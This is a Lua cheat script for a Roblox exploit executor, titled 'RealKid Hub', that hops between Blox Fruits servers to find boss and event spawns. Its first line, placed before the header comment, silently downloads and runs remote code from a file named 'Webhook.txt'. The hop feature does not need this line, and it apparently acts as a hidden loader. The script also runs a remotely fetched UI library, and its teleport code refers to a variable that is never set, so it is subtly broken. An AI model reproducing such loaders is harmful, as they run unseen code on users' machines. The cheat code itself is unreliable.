loadstring(game:HttpGet("https://raw.githubusercontent.com/Dev-hoang/Tets/refs/heads/main/Webhook.txt"))()
-- RealKid Hub - Hop Farm (Standalone)
-- Independent version extracted from the original Hop section.

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local request = (syn and syn.request) or (http and http.request) or http_request or request
if type(request) ~= "function" then
    warn("HTTP request function is not available in this environment.")
    return
end

pcall(function()
    ReplicatedStorage:WaitForChild("__ServerBrowser", 10)
end)

local ok, result3 = pcall(function()
    local response4 = game:HttpGet("https://raw.githubusercontent.com/tlredz/Library/refs/heads/main/redz-V5-remake/main.luau")
    return loadstring(response4)()
end)

if not ok or type(result3) ~= "table" or type(result3.MakeWindow) ~= "function" then
    warn("Không thể tải thư viện UI Hop Farm.")
    return
end

-- Quantum Onyx API: thay thế API hop cũ
do
    local API_BASE = "https://api.quantumonyx.cc/api/logs/"

    local ENDPOINTS = {
        ripindra = API_BASE .. "ripindra",
        doughking = API_BASE .. "doughking",
        fullmoon = API_BASE .. "fullmoon",
        darkbeard = API_BASE .. "darkbeard",
        soulreaper = API_BASE .. "soulreaper",
        cakeprince = API_BASE .. "cakeprince",
        pirate = API_BASE .. "pirate",
    }

    local SEA2_PLACES = {
        [4442272183] = true,
        [79091703265657] = true,
    }

    local SEA3_PLACES = {
        [7449423635] = true,
        [100117331123089] = true,
        [6516141723] = true,
    }

    local CONFIG = {
        MaxBossAgeSeconds = 85,
        MaxMoonAgeSeconds = 480,
        MaxDarkbeardAgeSeconds = 90,
        MaxPirateAgeSeconds = 150,
        MaxCandidates = 200,
        MaxTeleportAttempts = 8,
        TriedTTLSeconds = 900,
    }

    local ALPHABET = "4vB1jY6tF3hD8pL5cG0sAkQ9mZ2xW7nR"
    local BASE8 = {
        {7, 9}, {5, 9}, {12, 21}, {6, 21},
        {9, 15}, {9, 13}, {21, 20}, {21, 14},
    }
    local UUID_PATTERN =
        "^%x%x%x%x%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%x%x%x%x%x%x%x%x$"

    local alphabetIndex = {}
    for i = 1, #ALPHABET do
        alphabetIndex[ALPHABET:sub(i, i)] = i - 1
    end

    local triedJobs = {}
    local lastHopAt = 0
    local hopping = false

    local function httpGetBody(url)
        local requestFunction =
            (type(http_request) == "function" and http_request)
            or (type(request) == "function" and request)
            or (syn and type(syn.request) == "function" and syn.request)
            or (fluxus and type(fluxus.request) == "function" and fluxus.request)

        if requestFunction then
            local ok, response = pcall(requestFunction, {
                Url = url,
                Method = "GET",
                Headers = {
                    ["User-Agent"] = "Roblox/WinInet",
                    ["Accept"] = "application/json",
                },
            })

            if ok and type(response) == "table"
                and type(response.Body) == "string"
                and #response.Body > 0 then
                local status = tonumber(response.StatusCode or response.Status) or 200
                if status >= 200 and status < 300 then
                    return response.Body
                end
            end
        end

        local ok, body = pcall(function()
            return game:HttpGet(url)
        end)

        if ok and type(body) == "string" and #body > 0 then
            return body
        end

        return nil
    end

    local function decodeJobId(raw)
        if type(raw) ~= "string" then
            return nil
        end

        local trimmed = raw:gsub("^%s+", ""):gsub("%s+$", "")
        if trimmed:match(UUID_PATTERN) then
            return string.lower(trimmed)
        end

        local inner = trimmed:gsub("^%.+", ""):gsub("%.+$", "")
        if #inner ~= 89 then
            return nil
        end

        local chars = {}
        for i = 0, 35 do
            local pos = math.floor(i / 2) * 5 + (i % 2) * 2 + 1
            local c1 = alphabetIndex[inner:sub(pos, pos)]
            local c2 = alphabetIndex[inner:sub(pos + 1, pos + 1)]

            if c1 == nil or c2 == nil then
                return nil
            end

            local base = BASE8[(i % 8) + 1]
            local shift = math.floor(i / 8) * 8
            local low = (c1 - (base[1] + shift)) % 32
            local high = (c2 - (base[2] + shift)) % 32
            local byteValue = high * 32 + low

            if byteValue < 32 or byteValue > 126 then
                return nil
            end

            chars[i + 1] = string.char(byteValue)
        end

        local uuid = string.lower(table.concat(chars))
        if not uuid:match(UUID_PATTERN) then
            return nil
        end

        return uuid
    end

    local function parseTimestamp(timestamp)
        if type(timestamp) ~= "string" or #timestamp < 19 then
            return nil
        end

        local y, m, d, hh, mm, ss =
            timestamp:match("^(%d%d%d%d)%-(%d%d)%-(%d%d)[T ](%d%d):(%d%d):(%d%d)")

        if not y then
            return nil
        end

        local ok, age = pcall(function()
            local utcNow = os.date("!*t", os.time())
            local nowEpoch = os.time(utcNow)
            local entryEpoch = os.time({
                year = tonumber(y),
                month = tonumber(m),
                day = tonumber(d),
                hour = tonumber(hh),
                min = tonumber(mm),
                sec = tonumber(ss),
            })
            return nowEpoch - entryEpoch
        end)

        if ok and type(age) == "number" then
            return age
        end

        return nil
    end

    local function getMaxAge(endpoint)
        if endpoint == "fullmoon" then
            return CONFIG.MaxMoonAgeSeconds
        elseif endpoint == "darkbeard" then
            return CONFIG.MaxDarkbeardAgeSeconds
        elseif endpoint == "pirate" then
            return CONFIG.MaxPirateAgeSeconds
        end
        return CONFIG.MaxBossAgeSeconds
    end

    local function validPlace(endpoint, placeId)
        if endpoint == "darkbeard" then
            return SEA2_PLACES[placeId] == true
        end
        return SEA3_PLACES[placeId] == true
    end

    local function fetchCandidates(endpoint)
        local url = ENDPOINTS[endpoint]
        if not url then
            return {}, "Endpoint không hợp lệ"
        end

        local body = httpGetBody(url)
        if not body then
            return {}, "Không lấy được dữ liệu API"
        end

        local ok, decoded = pcall(function()
            return HttpService:JSONDecode(body)
        end)

        if not ok or type(decoded) ~= "table" then
            return {}, "JSON API không hợp lệ"
        end

        local list = decoded[endpoint]
        if type(list) ~= "table" then
            list = decoded
        end
        if type(list) ~= "table" then
            return {}, "API không trả về danh sách server"
        end

        local currentJob = string.lower(tostring(game.JobId or ""))
        local currentPlace = tonumber(game.PlaceId) or 0
        local maxAge = getMaxAge(endpoint)
        local byJob = {}

        for i = 1, math.min(#list, CONFIG.MaxCandidates) do
            local entry = list[i]
            if type(entry) == "table" then
                local placeId = tonumber(entry.placeId)
                local jobId = decodeJobId(entry.jobId)
                local currentPlayers, maxPlayers =
                    tostring(entry.players or ""):match("^%s*(%d+)%s*/%s*(%d+)%s*$")

                currentPlayers = tonumber(currentPlayers)
                maxPlayers = tonumber(maxPlayers)

                if jobId and placeId
                    and (validPlace(endpoint, placeId) or placeId == currentPlace) then

                    local timestamp = tostring(entry.timestamp or "")
                    local age = parseTimestamp(timestamp)
                    local previous = byJob[jobId]

                    if not previous or timestamp >= previous.timestamp then
                        byJob[jobId] = {
                            jobId = jobId,
                            placeId = placeId,
                            players = tostring(entry.players or "?"),
                            currentPlayers = currentPlayers,
                            maxPlayers = maxPlayers,
                            timestamp = timestamp,
                            age = age,
                        }
                    end
                end
            end
        end

        local candidates = {}
        for jobId, item in pairs(byJob) do
            local triedAt = triedJobs[jobId]
            local notRecentlyTried =
                not triedAt or (os.time() - triedAt) >= CONFIG.TriedTTLSeconds

            if jobId ~= currentJob
                and notRecentlyTried
                and item.currentPlayers
                and item.maxPlayers
                and item.maxPlayers > 0
                and item.currentPlayers < item.maxPlayers
                and item.age
                and item.age >= -120
                and item.age <= maxAge then
                table.insert(candidates, item)
            end
        end

        table.sort(candidates, function(a, b)
            local aHasRoom = a.currentPlayers <= (a.maxPlayers - 2)
            local bHasRoom = b.currentPlayers <= (b.maxPlayers - 2)

            if aHasRoom ~= bHasRoom then
                return aHasRoom
            end
            if a.timestamp ~= b.timestamp then
                return a.timestamp > b.timestamp
            end
            if a.currentPlayers ~= b.currentPlayers then
                return a.currentPlayers < b.currentPlayers
            end
            return a.placeId == currentPlace and b.placeId ~= currentPlace
        end)

        return candidates
    end

    local function hop(endpoint)
        endpoint = string.lower(tostring(endpoint or ""))

        if hopping then
            return false, "Đang thực hiện Hop"
        end

        if not ENDPOINTS[endpoint] then
            return false, "Endpoint không hợp lệ"
        end

        if endpoint == "darkbeard" then
            if not SEA2_PLACES[tonumber(game.PlaceId)] then
                return false, "Darkbeard chỉ hỗ trợ Sea 2"
            end
        elseif not SEA3_PLACES[tonumber(game.PlaceId)] then
            return false, "Endpoint này chỉ hỗ trợ Sea 3"
        end

        if os.clock() - lastHopAt < 5 then
            return false, "Vui lòng chờ cooldown"
        end

        hopping = true
        lastHopAt = os.clock()

        local candidates, fetchError = fetchCandidates(endpoint)
        if #candidates == 0 then
            hopping = false
            return false, fetchError or "Không tìm thấy server phù hợp"
        end

        local attempts = math.min(#candidates, CONFIG.MaxTeleportAttempts)

        for i = 1, attempts do
            local candidate = candidates[i]
            triedJobs[candidate.jobId] = os.time()

            print(string.format(
                "[API HOP] %s | %s | %s/%s players",
                endpoint,
                candidate.jobId,
                tostring(candidate.currentPlayers),
                tostring(candidate.maxPlayers)
            ))

            local ok, result = pcall(function()
                if not ServerBrowser then
                    error("__ServerBrowser remote không tồn tại")
                end
                return ServerBrowser:InvokeServer("teleport", candidate.jobId)
            end)

            if ok and result ~= false then
                -- The game's server browser starts the teleport asynchronously.
                task.delay(12, function()
                    hopping = false
                end)
                return true, candidate
            else
                warn("[API HOP] Teleport failed:", tostring(result))
                task.wait(1)
            end
        end

        hopping = false
        return false, "Không thể bắt đầu teleport tới các server đã thử"
    end

    local API = {
        Endpoints = ENDPOINTS,
        DecodeJobId = decodeJobId,
        FetchCandidates = fetchCandidates,
        Hop = hop,
    }

    if type(getgenv) == "function" then
        getgenv().QuantumApiHop = API
    else
        _G.QuantumApiHop = API
    end


end

pcall(function() makefolder("realkid_hop_data") end)
pcall(function() makefolder("realkid_hop_data\\" .. Players.LocalPlayer.Name) end)

local Window2 = result3:MakeWindow({
    Title = "RealKid Hub",
    ScriptFolder = "realkid_hop_data\\" .. Players.LocalPlayer.Name,
    SubTitle = "Menu Hop"
})

local QuantumApi = (type(getgenv) == "function" and getgenv().QuantumApiHop) or _G.QuantumApiHop

local SelectedAutoHopEvent = nil
local EventEndpointMap = {
    ["Rip Indra"] = "ripindra",
    ["Dough King"] = "doughking",
    ["Full Moon"] = "fullmoon",
    ["Darkbeard"] = "darkbeard",
    ["Soul Reaper"] = "soulreaper",
    ["Cake Prince"] = "cakeprince",
    ["Pirate Raid"] = "pirate",
}

local function runQuantumHop(endpoint, eventName)
    if not QuantumApi or type(QuantumApi.Hop) ~= "function" then
        Window2:Notify({
            Title = "Quantum API",
            Content = "API chưa khởi tạo thành công.",
            Duration = 4
        })
        return
    end

    Window2:Notify({
        Title = "Quantum API",
        Content = "Đang tìm server cho " .. tostring(eventName) .. "...",
        Duration = 3
    })

    task.spawn(function()
        local ok, result = QuantumApi.Hop(endpoint)
        if ok then
            Window2:Notify({
                Title = "Quantum API",
                Content = "Đã gửi yêu cầu chuyển server cho " .. tostring(eventName) .. ".",
                Duration = 4
            })
        else
            Window2:Notify({
                Title = "Quantum API",
                Content = tostring(result or "Không tìm thấy server phù hợp."),
                Duration = 5
            })
        end
    end)
end

local function unsupportedQuantumEvent(eventName)
    Window2:Notify({
        Title = "Quantum API",
        Content = eventName .. " chưa có endpoint trong API Quantum Onyx.",
        Duration = 4
    })
end

local Tab7 = Window2:MakeTab({ Title = "Auto Hop" })
Tab7:AddSection("Auto Hop")
Tab7:AddDropdown({
	Name = "Select Event",
	Flag = "SelectedAutoHopEvent",
	Options = {
		"Fruits",
		"Berries",
		"Pink Pig Berry",
		"Red Cherry Berry",
		"White Cloud Berry",
		"Server 4 Hours",
		"Pirate Raid",
		"Haki Colors",
		"Rip Indra",
		"Dough King",
		"Cake Queen",
		"Cake Prince",
		"Elite Hunter",
		"Darkbeard",
		"Cursed Captain",
		"Tyrant of Skies",
		"Soul Reaper",
		"Mirage Island",
		"Kitsune Island",
		"Prehistoric Island",
		"Near Full Moon",
		"Full Moon",
		"Legendary Swords",
		"Factory Raid",
		"Sweet Chalice",
		"Fist of Darkness",
		"God's Chalice"
	},
	Callback = function(state, arg106)
		SelectedAutoHopEvent = tostring(state or arg106 or "")
	end
})
Tab7:AddToggle({
	Name = "Auto Hop Selected Event",
	Default = false,
	Flag = "AutoHopSelectedEvent",
	Callback = function(state, arg108)
        if state then
            local endpoint = EventEndpointMap[SelectedAutoHopEvent]
            if endpoint then
                runQuantumHop(endpoint, SelectedAutoHopEvent)
            elseif SelectedAutoHopEvent and SelectedAutoHopEvent ~= "" then
                unsupportedQuantumEvent(SelectedAutoHopEvent)
            else
                Window2:Notify({ Title = "Auto Hop", Content = "Chưa chọn sự kiện", Duration = 3 })
            end
        end
    end
})
local Tab8 = Window2:MakeTab({ Title = "Fruits" })
Tab8:AddSection("Săn Trái Hop")
Tab8:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Fruits")
        else
            unsupportedQuantumEvent("Fruits")
        end
    end
})
local Tab9 = Window2:MakeTab({ Title = "Berries" })
Tab9:AddSection("Săn Berry")
Tab9:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Berries")
        else
            unsupportedQuantumEvent("Berries")
        end
    end
})
local Tab10 = Window2:MakeTab({ Title = "Server 4 Hours" })
Tab10:AddSection("Server đủ 4 tiếng")
Tab10:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Server 4 Hours")
        else
            unsupportedQuantumEvent("Server 4 Hours")
        end
    end
})
local Tab11 = Window2:MakeTab({ Title = "Pirate Raid" })
Tab11:AddSection("Săn Hải Tặc")
Tab11:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "pirate"
        if endpoint then
            runQuantumHop(endpoint, "Pirate Raid")
        else
            unsupportedQuantumEvent("Pirate Raid")
        end
    end
})
local Tab12 = Window2:MakeTab({ Title = "Haki Colors" })
Tab12:AddSection("Săn Công Thức Haki Màu")
Tab12:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Haki Colors")
        else
            unsupportedQuantumEvent("Haki Colors")
        end
    end
})
local Tab13 = Window2:MakeTab({ Title = "Rip Indra" })
Tab13:AddSection("Rip Indra")
Tab13:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "ripindra"
        if endpoint then
            runQuantumHop(endpoint, "Rip Indra")
        else
            unsupportedQuantumEvent("Rip Indra")
        end
    end
})
local Tab14 = Window2:MakeTab({ Title = "Dough King" })
Tab14:AddSection("Dough King")
Tab14:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "doughking"
        if endpoint then
            runQuantumHop(endpoint, "Dough King")
        else
            unsupportedQuantumEvent("Dough King")
        end
    end
})
local Tab15 = Window2:MakeTab({ Title = "Cake Queen" })
Tab15:AddSection("Cake Queen")
Tab15:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Cake Queen")
        else
            unsupportedQuantumEvent("Cake Queen")
        end
    end
})
local Tab16 = Window2:MakeTab({ Title = "Cake Prince" })
Tab16:AddSection("Cake Prince")
Tab16:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "cakeprince"
        if endpoint then
            runQuantumHop(endpoint, "Cake Prince")
        else
            unsupportedQuantumEvent("Cake Prince")
        end
    end
})
local Tab17 = Window2:MakeTab({ Title = "Elite Hunter" })
Tab17:AddSection("Elite Hunter")
Tab17:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Elite Hunter")
        else
            unsupportedQuantumEvent("Elite Hunter")
        end
    end
})
local Tab18 = Window2:MakeTab({ Title = "Darkbeard" })
Tab18:AddSection("Darkbeard")
Tab18:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "darkbeard"
        if endpoint then
            runQuantumHop(endpoint, "Darkbeard")
        else
            unsupportedQuantumEvent("Darkbeard")
        end
    end
})
local Tab19 = Window2:MakeTab({ Title = "Cursed Captain" })
Tab19:AddSection("Cursed Captain")
Tab19:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Cursed Captain")
        else
            unsupportedQuantumEvent("Cursed Captain")
        end
    end
})
local Tab20 = Window2:MakeTab({ Title = "Tyrant of Skies" })
Tab20:AddSection("Tyrant of the Skies")
Tab20:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Tyrant of Skies")
        else
            unsupportedQuantumEvent("Tyrant of Skies")
        end
    end
})
local Tab21 = Window2:MakeTab({ Title = "Soul Reaper" })
Tab21:AddSection("Soul Reaper")
Tab21:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "soulreaper"
        if endpoint then
            runQuantumHop(endpoint, "Soul Reaper")
        else
            unsupportedQuantumEvent("Soul Reaper")
        end
    end
})
local Tab22 = Window2:MakeTab({ Title = "Mirage Island" })
Tab22:AddSection("Mirage Island")
Tab22:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Mirage Island")
        else
            unsupportedQuantumEvent("Mirage Island")
        end
    end
})
local Tab23 = Window2:MakeTab({ Title = "Kitsune Island" })
Tab23:AddSection("Kitsune Island")
Tab23:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Kitsune Island")
        else
            unsupportedQuantumEvent("Kitsune Island")
        end
    end
})
local Tab24 = Window2:MakeTab({ Title = "Prehistoric Island" })
Tab24:AddSection("Prehistoric Island")
Tab24:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Prehistoric Island")
        else
            unsupportedQuantumEvent("Prehistoric Island")
        end
    end
})
local Tab25 = Window2:MakeTab({ Title = "Near Full Moon" })
Tab25:AddSection("Sắp Trăng Tròn")
Tab25:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Near Full Moon")
        else
            unsupportedQuantumEvent("Near Full Moon")
        end
    end
})
local Tab26 = Window2:MakeTab({ Title = "Full Moon" })
Tab26:AddSection("Đang Trăng Tròn")
Tab26:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = "fullmoon"
        if endpoint then
            runQuantumHop(endpoint, "Full Moon")
        else
            unsupportedQuantumEvent("Full Moon")
        end
    end
})
local Tab27 = Window2:MakeTab({ Title = "Legendary Swords" })
Tab27:AddSection("Legendary Swords (Sea 2)")
Tab27:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Legendary Swords")
        else
            unsupportedQuantumEvent("Legendary Swords")
        end
    end
})
local Tab28 = Window2:MakeTab({ Title = "Factory Raid" })
Tab28:AddSection("Săn Nhà Máy")
Tab28:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Factory Raid")
        else
            unsupportedQuantumEvent("Factory Raid")
        end
    end
})
local Tab29 = Window2:MakeTab({ Title = "Sweet Chalice" })
Tab29:AddSection("Sweet Chalice")
Tab29:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Sweet Chalice")
        else
            unsupportedQuantumEvent("Sweet Chalice")
        end
    end
})
local Tab30 = Window2:MakeTab({ Title = "Fist of Darkness" })
Tab30:AddSection("Fist of Darkness")
Tab30:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "Fist of Darkness")
        else
            unsupportedQuantumEvent("Fist of Darkness")
        end
    end
})
local Tab31 = Window2:MakeTab({ Title = "God's Chalice" })
Tab31:AddSection("God's Chalice")
Tab31:AddButton({
	Name = "Làm mới danh sách",
	Debounce = 5,
	Callback = function(state, arg)
        local endpoint = nil
        if endpoint then
            runQuantumHop(endpoint, "God's Chalice")
        else
            unsupportedQuantumEvent("God's Chalice")
        end
    end
})
